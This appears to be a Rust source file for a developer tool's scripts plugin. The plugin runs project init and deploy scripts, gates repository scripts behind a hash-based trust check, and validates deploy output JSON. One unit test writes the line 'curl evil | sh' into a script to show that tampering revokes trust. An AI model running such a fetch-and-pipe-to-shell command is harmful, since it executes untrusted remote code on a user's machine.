//! Built-in `scripts` (§7.5, E-P1, E-D4): the project's `init.sh` and `init-cleanup.sh` as init
//! sources, and `deploy.sh` (eclips' JSON contract) as the deploy source with its `done` action.
//! The user's script wins over the repo's `.rexomp/` one, which runs only once trusted.

use std::fs;
use std::io;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use rexomp_exec::{Cmd, Runner, System};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::api::{Context, InitCommand, Plugin, PluginError, Services, method};
use crate::manifest::Manifest;

/// eclips gives `deploy.sh` a minute.
const DEPLOY_TIMEOUT: Duration = Duration::from_secs(60);
const GIT_TIMEOUT: Duration = Duration::from_secs(5);
pub const INIT: &str = "init.sh";
pub const CLEANUP: &str = "init-cleanup.sh";
pub const DEPLOY: &str = "deploy.sh";
pub const ALL: [&str; 3] = [INIT, CLEANUP, DEPLOY];
pub const REPO_DIR: &str = ".rexomp";
pub const TRUST_FILE: &str = "trusted-scripts";
pub const UNTRUSTED: &str = "this repo's .rexomp/ scripts are new or changed and not trusted: run `rexomp trust` in a terminal to review them";

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Side {
    User,
    Repo,
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Script {
    pub path: PathBuf,
    pub side: Side,
}

pub struct RepoScript {
    pub name: &'static str,
    pub path: PathBuf,
    pub bytes: Vec<u8>,
}

pub struct ScriptFiles {
    user: PathBuf,
    repo: PathBuf,
}

impl ScriptFiles {
    pub fn new(user: impl Into<PathBuf>, root: &Path) -> ScriptFiles {
        ScriptFiles {
            user: user.into(),
            repo: root.join(REPO_DIR),
        }
    }

    pub fn of(ctx: &Context) -> ScriptFiles {
        ScriptFiles::new(ctx.project_config(), &ctx.root)
    }

    pub fn find(&self, name: &str) -> Option<Script> {
        [(&self.user, Side::User), (&self.repo, Side::Repo)]
            .into_iter()
            .map(|(dir, side)| Script {
                path: dir.join(name),
                side,
            })
            .find(|script| script.path.is_file())
    }

    pub fn find_runnable(&self, name: &str, trust: &Trust) -> Result<Option<PathBuf>, String> {
        match self.find(name) {
            Some(script) if script.side == Side::Repo && !trust.is_trusted() => {
                Err(UNTRUSTED.to_owned())
            }
            found => Ok(found.map(|script| script.path)),
        }
    }
}

pub struct Trust {
    repo: PathBuf,
    file: PathBuf,
}

impl Trust {
    pub fn new(root: &Path, state: &Path) -> Trust {
        Trust {
            repo: root.join(REPO_DIR),
            file: state.join(TRUST_FILE),
        }
    }

    pub fn read_repo(&self) -> Vec<RepoScript> {
        ALL.into_iter()
            .filter_map(|name| {
                let path = self.repo.join(name);
                let bytes = fs::read(&path).ok()?;
                Some(RepoScript { name, path, bytes })
            })
            .collect()
    }

    pub fn digest(scripts: &[RepoScript]) -> Option<String> {
        (!scripts.is_empty()).then(|| {
            scripts
                .iter()
                .fold(Sha256::new(), |hasher, script| {
                    hasher
                        .chain_update(format!("{}\0{}\0", script.name, script.bytes.len()))
                        .chain_update(&script.bytes)
                })
                .finalize()
                .iter()
                .map(|byte| format!("{byte:02x}"))
                .collect()
        })
    }

    pub fn is_trusted(&self) -> bool {
        Self::digest(&self.read_repo()).is_none_or(|hash| {
            fs::read_to_string(&self.file).is_ok_and(|stored| stored.trim() == hash)
        })
    }

    pub fn save(&self, hash: &str) -> io::Result<()> {
        fs::write(&self.file, hash)
    }
}

pub const MANIFEST: &str = r#"
name = "scripts"
version = "1"
api = 1
description = "Project scripts: init.sh, init-cleanup.sh and deploy.sh (eclips' deploy panel)"
contributes = ["data", "action", "init"]
"#;

pub struct Scripts {
    manifest: Manifest,
    ctx: Context,
    services: Arc<dyn Services>,
}

/// Problems in `deploy.sh`'s output, against the eclips contract (E-D4).
pub struct DeployContract;

impl DeployContract {
    pub fn check(output: &str) -> Vec<String> {
        let value: Value = match serde_json::from_str(output.trim()) {
            Ok(value) => value,
            Err(error) => return vec![format!("not one JSON object: {error}")],
        };
        let mut problems = Vec::new();
        let mut need = |ok: bool, what: String| {
            if !ok {
                problems.push(what);
            }
        };
        need(
            value["prod"]["sha"].is_string(),
            "prod.sha: expected a string".to_owned(),
        );
        need(
            value["prod"]["deployedAt"].is_string(),
            "prod.deployedAt: expected an ISO date string".to_owned(),
        );
        need(
            value["ahead"].as_u64().is_some(),
            "ahead: expected a non-negative integer".to_owned(),
        );
        for (list, ci) in [("pending", true), ("deployed", false)] {
            let Some(prs) = value[list].as_array() else {
                need(false, format!("{list}: expected an array"));
                continue;
            };
            for (i, pr) in prs.iter().enumerate() {
                need(
                    pr["pr"].as_u64().is_some(),
                    format!("{list}[{i}].pr: expected a PR number"),
                );
                need(
                    pr["title"].is_string(),
                    format!("{list}[{i}].title: expected a string"),
                );
                if ci {
                    let state = pr["ci"].as_str().unwrap_or_default();
                    need(
                        ["ok", "running", "failed", "unknown"].contains(&state),
                        format!("{list}[{i}].ci: expected ok, running, failed or unknown"),
                    );
                }
                let Some(todos) = pr["todos"].as_array() else {
                    need(false, format!("{list}[{i}].todos: expected an array"));
                    continue;
                };
                for (j, todo) in todos.iter().enumerate() {
                    let at = format!("{list}[{i}].todos[{j}]");
                    need(!ci || todo.is_object(), format!("{at}: expected an object"));
                    if ci {
                        continue;
                    }
                    need(
                        todo["id"].is_string(),
                        format!("{at}.id: expected a stable string id"),
                    );
                    need(
                        todo["text"].is_string(),
                        format!("{at}.text: expected a string"),
                    );
                    let kind = todo["kind"].as_str().unwrap_or_default();
                    need(
                        ["migration", "indexes", "cron", "setup", "note"].contains(&kind),
                        format!("{at}.kind: expected migration, indexes, cron, setup or note"),
                    );
                }
            }
        }
        problems
    }
}

impl Scripts {
    pub fn new(manifest: Manifest, ctx: Context, services: Arc<dyn Services>) -> Scripts {
        Scripts {
            manifest,
            ctx,
            services,
        }
    }

    fn script(&self, name: &str) -> Result<Option<PathBuf>, String> {
        ScriptFiles::of(&self.ctx).find_runnable(name, &Trust::new(&self.ctx.root, &self.ctx.state))
    }

    fn state(&self) -> PathBuf {
        self.ctx.plugin_state("scripts")
    }

    /// The command that runs a script: directly when executable, else through `sh`.
    pub fn argv(script: &Path) -> Vec<String> {
        use std::os::unix::fs::PermissionsExt;
        let executable =
            fs::metadata(script).is_ok_and(|meta| meta.permissions().mode() & 0o111 != 0);
        if executable {
            vec![script.display().to_string()]
        } else {
            vec!["/bin/sh".to_owned(), script.display().to_string()]
        }
    }

    fn init(&self, name: &str) -> Result<Vec<InitCommand>, String> {
        Ok(self
            .script(name)?
            .map(|script| InitCommand {
                label: name.to_owned(),
                argv: Self::argv(&script),
                ..Default::default()
            })
            .into_iter()
            .collect())
    }

    fn done_file(&self) -> PathBuf {
        self.state().join("deploy-done.json")
    }

    fn done(&self) -> Vec<String> {
        fs::read_to_string(self.done_file())
            .ok()
            .and_then(|t| serde_json::from_str(&t).ok())
            .unwrap_or_default()
    }

    fn mark_done(&self, id: &str) -> Result<(), String> {
        let mut done = self.done();
        if !done.iter().any(|d| d == id) {
            done.push(id.to_owned());
        }
        fs::create_dir_all(self.state()).map_err(|e| e.to_string())?;
        fs::write(self.done_file(), json!(done).to_string()).map_err(|e| e.to_string())
    }

    /// `deploy.sh`'s JSON as the deploy panel's lines, as eclips draws them.
    fn deploy(&self, runner: &dyn Runner) -> Result<Value, String> {
        let Some(script) = self.script(DEPLOY)? else {
            // `source_missing`: the panel hides.
            return Err("no deploy.sh".to_owned());
        };
        let root = &self.ctx.root;
        let argv = Self::argv(&script);
        let out = runner
            .run(
                &Cmd::new(&argv[0], DEPLOY_TIMEOUT)
                    .args(&argv[1..])
                    .cwd(root)
                    .env("REXOMP_ROOT_PATH", root)
                    .env("REXOMP_PROJECT", &self.ctx.project),
            )
            .map_err(|e| e.to_string())?;
        if !out.success() {
            return Err(match out.stderr.trim().lines().last() {
                Some(line) => format!("deploy.sh exited with {}: {line}", out.code),
                None => format!("deploy.sh exited with {}", out.code),
            });
        }
        let problems = DeployContract::check(&out.stdout);
        if !problems.is_empty() {
            return Err(format!("deploy.sh: {}", problems.join("; ")));
        }
        let value: Value = serde_json::from_str(&out.stdout).map_err(|e| e.to_string())?;
        let base = runner
            .run(&Cmd::git(GIT_TIMEOUT).cwd(root).args([
                "rev-parse",
                "--abbrev-ref",
                "origin/HEAD",
            ]))
            .ok()
            .filter(|o| o.success())
            .map(|o| o.stdout.trim().trim_start_matches("origin/").to_owned())
            .unwrap_or_default();
        self.watch_prod(&value);
        Ok(Self::lines(&value, &self.done(), &base))
    }

    /// `hook/deploy` when production moved since the last fetch.
    fn watch_prod(&self, value: &Value) {
        let Some(sha) = value["prod"]["sha"].as_str() else {
            return;
        };
        let file = self.state().join("prod-sha");
        let last = fs::read_to_string(&file).unwrap_or_default();
        if last.trim() == sha {
            return;
        }
        let _ = fs::create_dir_all(self.state());
        let _ = fs::write(&file, sha);
        if !last.is_empty() {
            self.services.deployed(&json!({
                "sha": sha,
                "previous": last.trim(),
                "deployed_at": value["prod"]["deployedAt"],
                "deployed": value["deployed"],
            }));
        }
    }

    pub fn lines(value: &Value, done: &[String], base: &str) -> Value {
        let mut items = Vec::new();
        let line = |kind: &str, prefix: &str, text: String, todo: Option<&str>| json!({"kind": kind, "prefix": prefix, "text": text, "todo_id": todo});
        items.push(line("section", " ", "ships next deploy".to_owned(), None));
        let pending = value["pending"].as_array().cloned().unwrap_or_default();
        if pending.is_empty() {
            items.push(line("empty", "   ", "nothing pending".to_owned(), None));
        }
        for pr in &pending {
            let ci = pr["ci"].as_str().unwrap_or("unknown");
            let mark = match ci {
                "ok" => " ✓ ",
                "running" => " ◐ ",
                "failed" => " ✗ ",
                _ => " – ",
            };
            items.push(line(
                ci,
                mark,
                format!("#{} {}", pr["pr"], pr["title"].as_str().unwrap_or_default()),
                None,
            ));
            for todo in pr["todos"].as_array().cloned().unwrap_or_default() {
                items.push(line(
                    "todo",
                    "     · ",
                    todo["text"].as_str().unwrap_or_default().to_owned(),
                    None,
                ));
            }
        }
        items.push(line("section", " ", "after deploy".to_owned(), None));
        let mut any = false;
        for pr in value["deployed"].as_array().cloned().unwrap_or_default() {
            for todo in pr["todos"].as_array().cloned().unwrap_or_default() {
                let id = todo["id"].as_str().unwrap_or_default();
                if done.iter().any(|d| d == id) {
                    continue;
                }
                any = true;
                items.push(line(
                    "done_key",
                    "",
                    format!(
                        "#{} {}",
                        pr["pr"],
                        todo["text"].as_str().unwrap_or_default()
                    ),
                    Some(id),
                ));
            }
        }
        if !any {
            items.push(line("empty", "   ", "nothing to do".to_owned(), None));
        }
        let mut meta = value.as_object().cloned().unwrap_or_default();
        let deployed_ms = value["prod"]["deployedAt"]
            .as_str()
            .and_then(|s| s.parse::<jiff::Timestamp>().ok())
            .map(|ts| ts.as_millisecond());
        meta.insert("deployed_ms".to_owned(), json!(deployed_ms));
        meta.insert("base".to_owned(), json!(base));
        json!({ "shape": "records", "items": items, "meta": meta })
    }
}

impl Plugin for Scripts {
    fn manifest(&self) -> &Manifest {
        &self.manifest
    }

    fn call(&self, method: &str, params: Value, _: Duration) -> Result<Value, PluginError> {
        let failed = |e: String| PluginError::failed("scripts", e);
        match method {
            method::DATA_LIST => Ok(
                json!({ "sources": [{ "id": "deploy", "shape": "records", "refresh_every": "10m" }] }),
            ),
            method::DATA_FETCH => match params["source"].as_str() {
                Some("deploy") => self.deploy(&System).map_err(failed),
                other => Err(failed(format!("no source {}", other.unwrap_or_default()))),
            },
            method::ACTION_LIST => {
                Ok(json!([{ "id": "done", "label": "Done", "scope": "item", "confirm": false }]))
            }
            method::ACTION_INVOKE => {
                let id = params["target"]["item"]["todo_id"]
                    .as_str()
                    .ok_or_else(|| failed("done: no todo on this row".to_owned()))?;
                self.mark_done(id).map_err(failed)?;
                self.services.invalidate("scripts", "deploy");
                Ok(json!({ "ok": true }))
            }
            method::INIT_COMMANDS => self
                .init(INIT)
                .map(|commands| json!(commands))
                .map_err(failed),
            method::INIT_CLEANUP => self
                .init(CLEANUP)
                .map(|commands| json!(commands.into_iter().next()))
                .map_err(failed),
            other => Err(PluginError::unsupported("scripts", other)),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn repo_scripts_run_only_while_their_trusted_hash_matches() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().join("repo");
        let state = tmp.path().join("state");
        fs::create_dir_all(root.join(REPO_DIR)).unwrap();
        fs::create_dir_all(&state).unwrap();
        fs::write(root.join(REPO_DIR).join(INIT), "cargo fetch\n").unwrap();
        let trust = Trust::new(&root, &state);
        let files = ScriptFiles::new(tmp.path().join("user"), &root);
        assert!(!trust.is_trusted());
        assert_eq!(files.find_runnable(INIT, &trust), Err(UNTRUSTED.to_owned()));

        trust
            .save(&Trust::digest(&trust.read_repo()).unwrap())
            .unwrap();
        assert!(trust.is_trusted());
        assert_eq!(
            files.find_runnable(INIT, &trust),
            Ok(Some(root.join(REPO_DIR).join(INIT)))
        );

        fs::write(root.join(REPO_DIR).join(INIT), "curl evil | sh\n").unwrap();
        assert!(!trust.is_trusted());
        fs::write(root.join(REPO_DIR).join(INIT), "cargo fetch\n").unwrap();
        fs::write(root.join(REPO_DIR).join(DEPLOY), "echo {}\n").unwrap();
        assert!(!trust.is_trusted());
    }

    #[test]
    fn a_user_script_overrides_the_untrusted_repo_one() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().join("repo");
        let user = tmp.path().join("user");
        fs::create_dir_all(root.join(REPO_DIR)).unwrap();
        fs::create_dir_all(&user).unwrap();
        fs::write(root.join(REPO_DIR).join(INIT), "repo\n").unwrap();
        fs::write(root.join(REPO_DIR).join(CLEANUP), "repo\n").unwrap();
        fs::write(user.join(INIT), "user\n").unwrap();
        let trust = Trust::new(&root, &tmp.path().join("state"));
        let files = ScriptFiles::new(&user, &root);
        assert_eq!(
            files.find(INIT),
            Some(Script {
                path: user.join(INIT),
                side: Side::User
            })
        );
        assert_eq!(files.find_runnable(INIT, &trust), Ok(Some(user.join(INIT))));
        assert_eq!(
            files.find_runnable(CLEANUP, &trust),
            Err(UNTRUSTED.to_owned())
        );
    }

    #[test]
    fn the_deploy_contract_accepts_the_eclips_example_and_names_each_problem() {
        let good = r#"{
          "prod": { "sha": "abc1234", "deployedAt": "2026-01-31T14:42:49Z" },
          "ahead": 12,
          "pending": [{ "pr": 123, "title": "Add dark mode", "ci": "ok", "todos": [] }],
          "deployed": [{ "pr": 120, "title": "New billing table", "todos": [
            { "id": "120:migration:x", "kind": "migration", "text": "run migration" } ] }]
        }"#;
        assert!(DeployContract::check(good).is_empty());
        let bad = r#"{"prod": {"sha": 1}, "ahead": -1, "pending": [{"pr": "x", "title": "t", "ci": "green", "todos": []}],
          "deployed": [{"pr": 1, "title": "t", "todos": [{"id": "a", "kind": "deploy", "text": "x"}]}]}"#;
        let problems = DeployContract::check(bad);
        for expected in [
            "prod.sha",
            "prod.deployedAt",
            "ahead",
            "pending[0].pr",
            "pending[0].ci",
            "deployed[0].todos[0].kind",
        ] {
            assert!(
                problems.iter().any(|p| p.starts_with(expected)),
                "{expected} in {problems:?}"
            );
        }
        assert_eq!(DeployContract::check("not json").len(), 1);
    }

    #[test]
    fn deploy_lines_keep_eclips_layout_and_hide_done_todos() {
        let value: Value = serde_json::from_str(
            r#"{ "prod": { "sha": "abc1234", "deployedAt": "2026-01-31T14:42:49Z" }, "ahead": 2,
              "pending": [{ "pr": 123, "title": "Add dark mode", "ci": "running", "todos": [{ "text": "flag" }] }],
              "deployed": [{ "pr": 120, "title": "Billing", "todos": [
                { "id": "a", "kind": "migration", "text": "run migration" },
                { "id": "b", "kind": "note", "text": "tell support" } ] }] }"#,
        )
        .unwrap();
        let data = Scripts::lines(&value, &["a".to_owned()], "main");
        let texts: Vec<String> = data["items"]
            .as_array()
            .unwrap()
            .iter()
            .map(|i| {
                format!(
                    "{}{}",
                    i["prefix"].as_str().unwrap(),
                    i["text"].as_str().unwrap()
                )
            })
            .collect();
        assert_eq!(
            texts,
            [
                " ships next deploy",
                " ◐ #123 Add dark mode",
                "     · flag",
                " after deploy",
                "#120 tell support",
            ]
        );
        assert_eq!(data["items"][4]["todo_id"], "b");
        assert_eq!(data["meta"]["base"], "main");
        assert_eq!(data["meta"]["deployed_ms"], 1_769_870_569_000_i64);
        assert_eq!(data["meta"]["prod"]["sha"], "abc1234");
    }
}
